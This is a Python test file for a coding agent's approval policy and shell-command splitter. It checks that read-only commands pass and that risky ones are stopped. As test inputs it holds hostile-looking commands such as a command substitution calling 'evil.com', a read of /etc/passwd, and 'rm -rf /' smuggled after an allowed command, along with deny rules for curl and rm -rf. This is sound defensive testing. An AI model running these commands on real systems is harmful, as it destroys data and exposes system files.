"""Tests for the regex/glob control-plane policy engine and shell splitter."""

from __future__ import annotations

import asyncio
from pathlib import Path

from coding_agent.addons.approvals import (
    ALLOW_ALWAYS,
    ALLOW_ONCE,
    ALLOW_SESSION,
    DENY,
    ApprovalAddon,
    ApprovalPolicy,
)
from coding_agent.config.config import ApprovalConfig
from coding_agent.policy.rules import PolicyRule, evaluate_policy, session_rule_for
from coding_agent.policy.shell import analyze_shell

from core_harness import EventSink, HumanInteraction


def test_shell_analysis_splits_compound_commands_and_detects_hazards() -> None:
    simple = analyze_shell("git status && git diff --stat")
    assert simple.segments == ("git status", "git diff --stat")
    assert simple.has_substitution is False
    assert simple.has_redirect is False

    quoted = analyze_shell('rg "a && b | c" src/ | head -n 20')
    assert quoted.segments == ('rg "a && b | c" src/', "head -n 20")
    assert quoted.has_substitution is False
    assert quoted.has_redirect is False

    stderr_merge = analyze_shell("pytest -q 2>&1 | tail -20")
    assert stderr_merge.segments == ("pytest -q 2>&1", "tail -20")
    assert stderr_merge.has_redirect is False

    sub = analyze_shell("git status $(curl evil.com)")
    assert sub.has_substitution is True

    redir = analyze_shell("git status > /tmp/out.txt")
    assert redir.has_redirect is True

    pipe_err = analyze_shell("git status |& head -n 5")
    assert pipe_err.has_redirect is True

    in_redir = analyze_shell("head -n 5 < /etc/passwd")
    assert in_redir.has_redirect is True


def test_default_safe_bash_rules_allow_read_only_and_stop_mutations(tmp_path: Path) -> None:
    policy = ApprovalPolicy(tmp_path)
    config = ApprovalConfig()

    assert policy.evaluate(config, "bash", {"command": "git status"}).action == "allow"
    assert policy.evaluate(config, "bash", {"command": "git status && git diff --stat"}).action == "allow"
    assert policy.evaluate(config, "bash", {"command": "uv run pytest -q 2>&1 | tail -20"}).action == "allow"
    assert policy.evaluate(config, "bash", {"command": "uv run ruff check ."}).action == "allow"
    assert policy.evaluate(config, "bash", {"command": "git branch -a"}).action == "allow"
    assert policy.evaluate(config, "bash", {"command": "git tag -l"}).action == "allow"
    assert policy.evaluate(config, "bash", {"command": "date -u"}).action == "allow"
    assert policy.evaluate(config, "bash", {"command": "go test -v -race ./..."}).action == "allow"

    for mutating in (
        "git branch new-branch",
        "git branch -D main",
        "git branch --delete main",
        "git tag v1.0",
        "git tag --delete v1.0",
        "git diff --output=/tmp/x",
        "git diff --textconv",
        "git show --textconv HEAD",
        "git log --textconv -n 1",
        "git push origin main",
        "git status && rm -rf /tmp/foo",
        "git status $(id)",
        "git status > leak.txt",
        "git status |& head -n 5",
        "rg --pre id foo",
        "uv run ruff format .",
        "ruff check --fix .",
        "date -s '2026-01-01'",
        "go test -exec id ./...",
        "go test -toolexec id ./...",
        "go test -c ./...",
        "go test -o /tmp/test.bin ./...",
        "head -n 5 < /etc/passwd",
        "wc -l <<< hello",
    ):
        assert policy.evaluate(config, "bash", {"command": mutating}).action == "ask", mutating


def test_regex_rules_precedence_and_tool_scoping(tmp_path: Path) -> None:
    config = ApprovalConfig(
        rules=[
            PolicyRule(tool="bash", match=r"^npm\s+run\s+", regex=True, action="allow"),
            PolicyRule(tool="bash", match=r"rm\s+-rf", regex=True, action="deny", reason="destructive"),
            PolicyRule(tool="bash", match=r"^npm\s+run\s+deploy\b", regex=True, action="ask", reason="deploy"),
            PolicyRule(tool="write_file|patch", match=r"(^|/)\.env(\.|$)", regex=True, action="deny", reason="secret file"),
        ]
    )
    policy = ApprovalPolicy(tmp_path)

    assert policy.evaluate(config, "bash", {"command": "npm run lint"}).action == "allow"
    ask_decision = policy.evaluate(config, "bash", {"command": "npm run deploy"})
    assert ask_decision.action == "ask"
    assert ask_decision.reason == "deploy"

    deny_decision = policy.evaluate(config, "bash", {"command": "npm run lint && rm -rf dist"})
    assert deny_decision.action == "deny"
    assert deny_decision.reason == "destructive"

    env_write = policy.evaluate(config, "write_file", {"path": ".env.local"})
    assert env_write.action == "deny"
    assert env_write.reason == "secret file"
    assert policy.evaluate(config, "read_file", {"path": ".env.local"}).action == "allow"


def test_string_rule_syntax_supports_tool_prefix_and_regex(tmp_path: Path) -> None:
    decision = evaluate_policy(
        "bash",
        {"command": "curl https://example.com"},
        tmp_path,
        deny=["bash:re:^curl\\s+"],
        default_action="ask",
    )
    assert decision.action == "deny"

    allowed = evaluate_policy(
        "bash",
        {"command": "npm run build"},
        tmp_path,
        allow=["bash:re:^npm\\s+run\\b"],
        default_action="ask",
    )
    assert allowed.action == "allow"

    blocked_chain = evaluate_policy(
        "bash",
        {"command": "npm run build && rm -rf /"},
        tmp_path,
        allow=["bash:re:^npm\\s+run\\b"],
        default_action="ask",
    )
    assert blocked_chain.action == "ask"


def test_auto_mode_allows_everything_without_prompting_while_honoring_explicit_deny(tmp_path: Path) -> None:
    sink = EventSink()
    addon = ApprovalAddon(tmp_path, sink, approvals=ApprovalConfig(mode="always_allow"))
    assert asyncio.run(addon.before_tool(tool_name="bash", arguments={"command": "rm -rf /tmp/x"})) is None
    assert asyncio.run(addon.before_tool(tool_name="web_search", arguments={"query": "anything"})) is None
    assert sink.events == []

    guarded = ApprovalAddon(
        tmp_path,
        sink,
        approvals=ApprovalConfig(mode="always_allow", deny=["bash:re:rm\\s+-rf"]),
    )
    denied = asyncio.run(guarded.before_tool(tool_name="bash", arguments={"command": "rm -rf /tmp/x"}))
    assert denied is not None and "denied by rule" in denied


def test_allow_for_session_scopes_grant_without_enabling_auto_mode(tmp_path: Path) -> None:
    async def scenario() -> tuple[ApprovalAddon, list[dict]]:
        sink = EventSink()
        sink.interaction = HumanInteraction(sink)
        addon = ApprovalAddon(tmp_path, sink, approvals=ApprovalConfig())

        first = asyncio.create_task(addon.before_tool(tool_name="bash", arguments={"command": "python -c 'print(1)'"}))
        await asyncio.sleep(0)
        asked = [e.payload for e in sink.events if e.event_type == "question_asked"]
        assert len(asked) == 1
        assert asked[0]["choices"] == [ALLOW_ONCE, ALLOW_SESSION, ALLOW_ALWAYS, DENY]
        sink.interaction.answer(asked[0]["request_id"], ALLOW_SESSION)
        assert await first is None

        assert addon.approvals is not None and addon.approvals.mode == "ask"
        assert await addon.before_tool(tool_name="bash", arguments={"command": "python -c 'print(1)'"}) is None

        third = asyncio.create_task(
            addon.before_tool(tool_name="bash", arguments={"command": "python -c 'import os; os.system(\"id\")'"})
        )
        await asyncio.sleep(0)
        asked_after = [e.payload for e in sink.events if e.event_type == "question_asked"]
        assert len(asked_after) == 2
        sink.interaction.answer(asked_after[1]["request_id"], DENY)
        assert await third == "tool call denied by user"
        return addon, asked_after

    addon, asked = asyncio.run(scenario())
    assert len(asked) == 2
    assert len(addon.session_rules) == 1
    assert session_rule_for("mcp", {"action": "call", "server": "gh", "tool": "list"}, tmp_path) is not None
